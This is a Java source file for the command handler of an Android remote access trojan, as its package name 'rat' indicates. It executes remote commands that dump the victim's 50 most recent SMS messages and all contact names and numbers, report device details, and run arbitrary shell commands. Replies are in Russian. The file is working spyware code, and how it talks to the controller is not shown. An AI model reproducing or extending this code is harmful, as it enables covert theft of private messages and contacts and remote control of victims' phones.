package com.example.rat;

import android.content.Context;
import android.database.Cursor;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.os.BatteryManager;

public class CommandHandler {
    public static String execute(Context ctx, String cmd) {
        try {
            String c = cmd.toLowerCase();
            if (c.startsWith("/sms")) return dumpSms(ctx);
            if (c.startsWith("/contacts")) return dumpContacts(ctx);
            if (c.startsWith("/device")) return deviceInfo();
            if (c.startsWith("/shell ")) return runShell(cmd.substring(7));
            if (c.startsWith("/battery")) return batteryInfo(ctx);
            if (c.startsWith("/help")) return helpText();
            return "неизвестная команда. /help";
        } catch (Exception e) { return "ошибка: " + e.getMessage(); }
    }

    public static String deviceInfo() {
        return android.os.Build.MANUFACTURER + " " + android.os.Build.MODEL
                + "\nAndroid " + android.os.Build.VERSION.RELEASE
                + "\nSDK " + android.os.Build.VERSION.SDK_INT;
    }

    private static String dumpSms(Context ctx) {
        StringBuilder sb = new StringBuilder();
        Cursor c = ctx.getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, "date DESC LIMIT 50");
        if (c != null) {
            while (c.moveToNext()) {
                sb.append(c.getString(c.getColumnIndexOrThrow("address"))).append(": ")
                  .append(c.getString(c.getColumnIndexOrThrow("body"))).append("\n");
            }
            c.close();
        }
        return sb.length() > 0 ? sb.toString() : "СМС не найдены.";
    }

    private static String dumpContacts(Context ctx) {
        StringBuilder sb = new StringBuilder();
        Cursor c = ctx.getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (c != null) {
            while (c.moveToNext()) {
                sb.append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                  .append(": ").append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))).append("\n");
            }
            c.close();
        }
        return sb.length() > 0 ? sb.toString() : "Контакты не найдены.";
    }

    private static String runShell(String cmd) {
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
            java.io.BufferedReader r = new java.io.BufferedReader(new java.io.InputStreamReader(p.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = r.readLine()) != null) sb.append(line).append("\n");
            p.waitFor();
            return sb.length() > 0 ? sb.toString() : "Пустой вывод.";
        } catch (Exception e) { return "shell err: " + e.getMessage(); }
    }

    public static String batteryInfo(Context ctx) {
        BatteryManager bm = (BatteryManager) ctx.getSystemService(Context.BATTERY_SERVICE);
        int lvl = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
        return "Батарея: " + lvl + "%";
    }

    public static String helpText() {
        return "/device — инфо\n/sms — СМС\n/contacts — контакты\n/battery — заряд\n/shell <cmd> — консоль\n/help — справка";
    }
}
